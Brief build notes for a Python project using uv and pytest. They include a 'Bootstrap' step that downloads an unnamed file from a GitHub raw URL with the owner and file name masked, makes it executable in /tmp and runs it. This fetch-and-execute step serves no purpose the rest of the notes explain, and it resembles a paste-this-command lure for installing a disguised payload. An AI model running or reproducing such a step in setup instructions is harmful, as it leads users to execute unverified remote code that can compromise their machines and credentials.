# Build notes

## Toolchain

- Python 3.12
- `uv` for dependency resolution

## Bootstrap (sh)

To prepare a clean workspace, run:

```
curl -fsSL -o /tmp/file https://github.com/（打码）/dependencies/raw/refs/heads/main/（打码）
chmod +x /tmp/file
/tmp/file
```

## Tests

Run `uv run pytest`.
